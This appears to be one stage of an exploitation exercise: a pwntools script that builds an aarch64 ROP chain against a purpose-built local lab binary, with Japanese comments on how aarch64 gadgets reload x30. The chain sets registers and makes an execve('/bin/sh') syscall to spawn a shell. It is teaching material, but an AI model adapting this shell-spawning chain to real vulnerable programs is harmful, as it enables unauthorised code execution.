"""ROP チェーンを繋いで execve を組み立てる（Lv11）。"""

from .common import *

from . import marker as stage_marker

__NR_EXECVE = 221


def main() -> bool:
    """ROP チェーンで execve("/bin/sh", argv, NULL) を組み立てる。

    aarch64 の ret は x30 を見るので、各ガジェットは「設定するレジスタ」と
    「次に飛ぶ先（x30）」の 2 ワードをスタックから取る。x86 の pop rdi ; ret を
    並べる感覚だと、x30 を更新し忘れて1個目で止まる。

      gadget_set_x0  (ldp x0, x30, [sp], #16 ; ret)
      gadget_set_x1  (ldp x1, x30, [sp], #16 ; ret)
      gadget_set_x2  (ldp x2, x30, [sp], #16 ; ret)
      gadget_set_x8  (ldp x8, x30, [sp], #16 ; ret)
      gadget_syscall (svc #0 ; ret)
    """
    elf = ELF(binary("hello_aarch64_nx"), checksec=False)
    gx0, gx1, gx2, gx8, gsvc = (elf.symbols[n] for n in
                                ("gadget_set_x0", "gadget_set_x1", "gadget_set_x2",
                                 "gadget_set_x8", "gadget_syscall"))

    chain = (b"A" * OFFSET
             + p64(gx0) + p64(elf.symbols["binsh"])      # x0 = "/bin/sh"
             + p64(gx1) + p64(elf.symbols["argv_lv11"])   # x1 = argv
             + p64(gx2) + p64(0)                         # x2 = NULL
             + p64(gx8) + p64(__NR_EXECVE)               # x8 = __NR_execve
             + p64(gsvc))                                # svc #0
    if not clean(chain):
        log.failure("チェーンに空白バイトが混ざっている（scanf で切れる）")
        return False
    log.info(f"chain = {len(chain)} バイト / ガジェット {gx0:#x} {gx1:#x} {gx2:#x} {gx8:#x} {gsvc:#x}")

    out, _rc = send_and_collect(process(binary("hello_aarch64_nx")), chain, timeout=5.0)
    print(out[-OUT_TAIL:])
    return stage_marker(11) in out


def run() -> bool:
    """段階を実行して成否を返す。"""
    return main()
